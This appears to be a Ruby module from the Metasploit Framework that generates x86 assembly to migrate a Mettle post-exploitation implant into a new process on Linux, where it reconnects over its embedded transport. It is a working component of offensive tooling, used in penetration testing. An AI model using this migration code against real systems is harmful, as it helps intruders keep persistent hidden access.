# -*- coding: binary -*-
# frozen_string_literal: true

require 'rex/elfparsey'

module Msf
  # Payload that supports reconnecting migrations on x86.
  module Payload::Linux::X86::MigrateHttp
    include Msf::Payload::Linux::X86::Migrate

    #
    # Starts a Mettle process image which reconnects using its embedded transport.
    # @param opts [Hash] Options containing the ELF process image in :payload
    # @return [String] Assembly for the child process
    #
    def generate_migrate(opts = {})
      entry_offset = elf_entry_point(opts.fetch(:payload))

      %(
      pop eax                    ; discard source pid
      pop eax                    ; discard source transport fd
      pop esi                    ; process image address
      pop ebp                    ; migration pipe descriptors

      and esp, -16
      sub esp, 4                 ; align the argc=3 initial stack
      push 0x6d                  ; argv[0] = "m"
      mov edx, esp

      xor ebx, ebx
      push ebx                   ; AT_NULL value
      push ebx                   ; AT_NULL type
      push esi                   ; AT_BASE value
      push 7                     ; AT_BASE type
      push ebx                   ; envp terminator
      push ebx                   ; argv terminator
      push ebp                   ; argv[2] = migration pipe descriptors
      push -1                    ; argv[1] = no inherited transport fd
      push edx                   ; argv[0]
      push 3                     ; argc

      add esi, #{entry_offset}
      jmp esi
    )
    end

    private

    def elf_entry_point(payload)
      Rex::ElfParsey::Elf.new(Rex::ImageSource::Memory.new(payload)).elf_header.e_entry
    end
  end
end
